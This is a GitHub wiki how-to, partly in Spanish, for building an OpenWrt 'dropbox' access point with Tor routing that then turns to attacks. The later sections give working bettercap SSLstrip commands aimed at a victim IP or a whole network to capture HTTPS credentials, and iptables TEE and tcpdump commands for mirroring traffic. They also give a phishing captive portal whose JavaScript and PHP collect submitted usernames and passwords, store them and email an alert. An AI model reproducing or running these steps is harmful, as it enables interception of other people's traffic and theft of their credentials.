# Welcome to the Lan-Dropbox wiki-nstructions!!!

I needed a wireless access point with some network functions for home and I found this Chinese model at a good price in which OpenWRT and some tools can be installed.

![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/1.png)

### Go check if there is firmware for this device on the official site.

![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/2.png)
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/3.png)
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/4.png)

## 1 INSTALL OPENWRT:
http://archive.openwrt.org/chaos_calmer/15.05.1/ramips/mt7620/
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/5.png)
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/6.png)
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/7.png)
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/9.png)

### Copy the OpenWrt’s root filesystem onto an external USB flash drive:
```console
opkg update
opkg install block-mount
opkg install fdisk
```

### Activate USB support and ext4 file system
```console
opkg install kmod-usb-storage
opkg install kmod-fs-ext4
opkg install e2fsprogs
fdisk -l
```

### Delete partition and create a new one
```console
fdisk /dev/sda

root@OpenWrt:~# fdisk /dev/sdaCommand (m for help): d
Selected partition 1
Partition 1 has been deleted.

Command (m for help): w
The partition table has been altered.
Calling ioctl() to re-read partition table.
Syncing disks.

Create the new partition, 
root@OpenWrt:~# fdisk /dev/sda

Welcome to fdisk (util-linux 2.25.2).
Changes will remain in memory only, until you decide to write them.
Be careful before using the write command.

Command (m for help): n
Partition type
 p primary (0 primary, 0 extended, 4 free)
 e extended (container for logical partitions)
Select (default p): p
Partition number (1-4, default 1): 
First sector (2048-61489151, default 2048): 
Last sector, +sectors or +size{K,M,G,T,P} (2048-61489151, default 61489151):

Created a new partition 1 of type 'Linux' and of size 29.3 GiB.

Command (m for help): w
The partition table has been altered.
Calling ioctl() to re-read partition table.
Syncing disks.
```

### Format the drive to ex4.
```console
kfs.ext4 /dev/sda1
```

![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/9.png)

### Create a mount point and mount the partition you just created.
```console
mkdir /mnt/sda1
mount /dev/sda1 /mnt/sda1
```

### Copy the current file system to the USB stick partition.
```console
mkdir -p /tmp/cproot
mount --bind / /tmp/cproot
tar -C /tmp/cproot -cvf - . | tar -C /mnt/sda1 -xf -
umount /tmp/cproot
```

### Install nano
```console
opkg install nano
```
### Next use fstab to mount the USB drive when it boots up and use it as root
```console
block detect > /etc/config/fstab (create the initial /etc/config/fstab if not exist) or 
nano /etc/config/fstab
```
Add the following to the text file.
```console
config 'mount'
 option target /
 option device /dev/sda1
 option fstype ext4
 option options rw,sync
 option enabled 1
 option enabled_fsck 0
```
### Restart and test:

-------foto

### See the space with df:
```console
df
```
-------foto

###  So far, ap with OpenWRT and 4GB of space for tools, captures ... and also add anonymity with tor.


# 2 - OpenWrt Tor proxy and anonymizing middlebox setup

## OpenWrt routed AP setup
### Login to the router via ssh, and take backup of all related configuration files, change the ssh IP according to your setup.
```console
ssh root@192.168.1.1
cp /etc/config/network  /etc/config/network.bac
cp /etc/config/dhcp     /etc/config/dhcp.bac
cp /etc/config/firewall /etc/config/firewall.bac
cp /etc/config/wireless /etc/config/wireless.bac
```
### Edit /etc/config/network and add a new network interface wifi
```console
config interface   'wifi'
    option proto   'static'
    option ipaddr  '192.168.2.1'
    option netmask '255.255.255.0'
```
### Edit /etc/config/dhcp and create new DHCP pool for the wifi interface
```console
config dhcp 'wifi'
    option interface    'wifi'
    option start        '100'    
    option limit        '150'    
    option leasetime    '12h' 
```
### Edit /etc/config/firewall and create a new firewall zone wifi and setup forwarding rules
```console
config zone
    option name    'wifi'
    option input   'ACCEPT'
    option output  'ACCEPT'
    option forward 'REJECT'
    option network 'wifi'

config forwarding
    option src     'wifi'
    option dest    'wan' 

config forwarding
    option src     'wan'
    option dest    'wifi'
```
### Edit /etc/config/wireless to modify the existing Wi-Fi hotspot setup, change the option network to wifi from lan in the wifi-iface section.
```console
config wifi-device    'radio0'
    option type       'mac80211'
    option hwmode     '11g'
    option path       'platform/ar933x_wmac'
    option htmode     'HT20'
    option channel    '1'
    option country    'IN'
    option txpower    '20'

config wifi-iface
    option device     'radio0'
    option ssid       'TorAP'
    option mode       'ap'
    option network    'wifi'
    option disabled   '0'
    option encryption 'psk2'
    option key        '2GardeniasParaTi'
```
### Bring up the wifi network interface and restart dnsmasq and network service.
```console
ifup wifi
/etc/init.d/dnsmasq  restart
/etc/init.d/network  restart
```

## OpenWrt tor setup

### Instalar Tor
```console
opkg update
opkg install tor
```
### I store the Tor related data in the /etc/tor/data folder instead of /var/lib/tor
```console
mkdir -p /etc/tor/data
```
### Backup 
```console
cp /etc/tor/torrc /etc/tor/torrc.bac
```
### Create a new Tor config file
```console
nano /etc/tor/torrc
```
### Configuration:
```console
DataDirectory /etc/tor/data/
Log notice file /etc/tor/data/notices.log

AllowUnverifiedNodes middle,rendezvous
VirtualAddrNetworkIPv4 10.192.0.0/11
AutomapHostsSuffixes .onion,.exit
AutomapHostsOnResolve 1

TransPort 9040
TransListenAddress 192.168.2.1

DNSPort 9053
DNSListenAddress 192.168.2.1

SocksPort 9050
SocksBindAddress 192.168.2.1:9050
SocksBindAddress 192.168.1.1:9050
```

### Tor start:
```console
/etc/init.d/tor start
```
### Monitor the Tor log data
```console
tail -f /etc/tor/data/notices.log (create first archive if dont exist)
```
edit Tor init script, `/etc/init.d/tor` to successfully start tor at every boot. I've to add some delay before starting the main tor process. Add sleep 30 before the procd_open_instance line close to the end of `/etc/init.d/tor` file.


## Firewall rules to forward all internet traffic through Tor network
Add iptables rules to forward all traffic from wlan0 interface through Tor network.

### Edit `/etc/firewall.user` file:
```console
tor_rules() {
iptables -t nat -A PREROUTING -i wlan0 -p tcp --dport 22 -j REDIRECT --to-ports 22
iptables -t nat -A PREROUTING -i wlan0 -p tcp --dport 9050 -j REDIRECT --to-ports 9050
iptables -t nat -A PREROUTING -i wlan0 -p udp --dport 53 -j REDIRECT --to-ports 9053
iptables -t nat -A PREROUTING -i wlan0 -p tcp --syn -j REDIRECT --to-ports 9040
}
tor_rules
```
### Restart the firewall service to take the changes effect.
```console
/etc/init.d/firewall restart
```
This rules wouldn't redirect ssh and SOCKS proxy requests from any device connected through WiFi .

### Avoiding  issues due to low RAM
Adding a swap space will improve the scenario to a great extent, 8-16 MB of swap space is fine, it never consumes more than 2-3 MB of swap space.
To add swap space, it may used a dedicated swap partition or simply create a swap file and use it.
```console
dd if=/dev/zero of=/swap_file bs=1M count=32
mkswap /swap_file
echo 95 > /proc/sys/vm/swappiness
swapon /swap_file
```
### To make it permanent add vm.swappiness=95 to the `/etc/sysctl.conf` file.
```console
echo 'vm.swappiness=95' >>  /etc/sysctl.conf
```
Add swapon /swap_file to `/etc/rc.local` before the `exit 0` line, that's all. Here's how you can check memory usage after activating the swap.

## Test the OpenWrt Tor transparent proxy and auto forwarding
Connect a device to the new Wi-Fi hotspot, the connected device should receive a IP address in the 192.168.2.0/24 range. Check if Tor working or not, open up https://check.torproject.org/ in a browser to verify.

For check your public IP
```console
wget -cq http://ident.me -O -
```
In firefox proxy configuration is pretty simple, open Edit > Preferences > Advanced > Network > Connection > Settings from the menu bar. Then choose Manual proxy configuration set SOCKS host to 192.168.2.1 and Port 9050 and SOCKS v5 and must check the Remote DNS option. A screenshot bellow,
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/ff_proxy_config.png)


# Analyzing with "Remote Wireshark Listener"

### SSH on the router with OpenWrt installed (port 22) and install `iptables-mod-tee` with the following command:
```console
opkg update
opkg install iptables-mod-tee
```
### Run the following iptables command to "redirect copy of each IP-packet (-s) from the interface (-o) to the ap-IP (-gateway)"
```console
iptables -A POSTROUTING -t mangle -o br-lan ! -s 192.168.9.121 -j TEE --gateway 192.168.9.183
```
### Run the following command to "redirect copy of each packet by-IP (-d) from the interface (-o) to ap-IP (-gateway)"
```console
iptables -A PREROUTING -t mangle -i br-lan ! -d 192.168.9.121 -j TEE --gateway 192.168.9.183
```
### Capture traffic in Wireshark with the following filter applied:
```console
(ip.src == 192.168.9.121) || (ip.dst == 192.168.9.121)
```
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/wire.png)

## Capturing communication with tcpdump:
### SSH on the router and install "tcpdump" with the following command:
```console
opkg update
opkg install tcpdump
```
### Execute the following command to listen in the interface (-i) and save the information captured in a file (-w) and with details while doing it (-v).
```console
tcpdump -i any -v -w pcap.cap
```
Open the pcap.cap file with Wireshark for further analysis.

# Obtain HTTPS credentials with Bettercap and SSLstrip
### Installation of dependencies
```console
apt-get install build-essential ruby-dev libpcap-dev
```
### Clone the repository
```console
git clone https://github.com/evilsocket/bettercap
```
### Position ourselves in the project folder
```console
cd bettercap
```
### Build the gems.
```console
gem build bettercap.gemspec
```
### Install the gems
```console
gem install bettercap*.gem
```
### Open a terminal and write:
```console
bettercap
```
We should see all devices connected to our network, IP 192.168.100.251.
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/better.png)

```console
bettercap -T [IP VÍCTIMA] --proxy -P POST
```
In my case it would be as follows: `bettercap -T 192.168.100.251 -proxy -P POST`

If we want the attack to be made to the entire network, we simply do not specify the IP of the victim, and it will start to capture all the network traffic.
```console
bettercap -T --proxy -P POST
```

Once the victim accesses any https page (in this case Facebook).
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/face.png)

We can see the deciphered traffic, and therefore, the credentials in clear text.
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/test1.png)


# Capacitive portal for OpenWRT
Install NoDogSplash through the web interface or from Github

### Install PHP
Since the NoDogSplash server is not compatible with PHP, this allows me to use PHP with the default OpenWRT uHTTPd server without installing another independent web server. Installing PHP is easy through SSH with the command

```console
opkg install php5 php5-cgi.
```
If this does not work, make sure you have the line `src/gz barrier_breaker_oldpackages http://downloads.openwrt.org/barrier_breaker/14.07/ar71xx/generic/packages/oldpackages/` in your `/etc/opkg.config` file and update the list of packages.

In `/etc/config/uhttpd`, add the interpreter of the line list `.php = /usr/bin/php-cgi` to the 'main' section.

### Set up the welcome page and capture the credentials
We want to create a specific presentation page for our target environment in an attempt to trick users into sending their credentials. We could also try to run malicious JavaScript or serve a malicious file such as an executable file, a browser extension or PDF.

Para capturar las credenciales enviadas, utilizo el siguiente código para el formulario de inicio de sesión (snippet):
```console
<script type="text/javascript">
 function submitTextToCapture() {
      username = document.getElementById("username").value;
      password = document.getElementById("password").value;
      window.location = "http://192.168.0.1/capture.php?username=" + username + "&password=" + password;
    }
</script>
<form class="login-form">
 <input type="text" id="username" placeholder="username"/>
 <input type="password" id ="password" placeholder="password"/>
 <button type="button" id="button" onclick="submitTextToCapture()">Continue</button>
</form>

```
This presentation page is served from the NoDogSplash server (/etc/nodegsplash/htdocs/) using port 2050. After a user enters their credentials and sends them, window.location redirects the user to capture.php that is served from the default value of OpenWRT uHTTPd server (/www/) on port 80. Sending credentials to our capture.php page now gives us the ability to use PHP to perform the actions we want. As an example, I want to store the credentials in the router and send me an email to notify me once the credentials have been captured.
### To write to a local file I use the PHP fwrite function:
```console
$username = $_GET["username"];
$password = $_GET["password"];
$redir = "http://192.168.0.1/splash_error.html";
$file = fopen("stored.txt", "a");
fwrite($file, "Username: " . $username . "\n" . "Password: " . $password . "\n\n");
fclose($file);
```
### To send an alert by email, install msmtp on the router by executing the command:
```console
opkg install msmtp 
```
### Once installed, edit the configuration file /etc/msmtprc to include mail host information:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/mail.png)

El archivo `php.ini` se debe editar para incluir la línea `sendmail_path = "/usr/bin/msmtp -C /etc/msmtprc`. 

The following code in `capture.php` to send an alert by email with certain information about the client and redirect them to a fake error page:

```console
$ip = $_SERVER['REMOTE_ADDR'];
$browser = $_SERVER['HTTP_USER_AGENT'];
$referrer = $_SERVER['HTTP_REFERER'];
```

The final result is an email alert and the credentials that are stored in a local file on the router:
![](https://github.com/pollonegro/Lan-Dropbox/blob/master/img/pas.png)





--------------------              en        construccion              --------------------






Fuentes:
https://wiki.openwrt.org/doc/howto/extroot
https://medium.com/@tomac/a-15-openwrt-based-diy-pen-test-dropbox-26a98a5fa5e5
http://www.rationallyparanoid.com/articles/tcpdump.html
https://www.bettercap.org/legacy/























```console

```

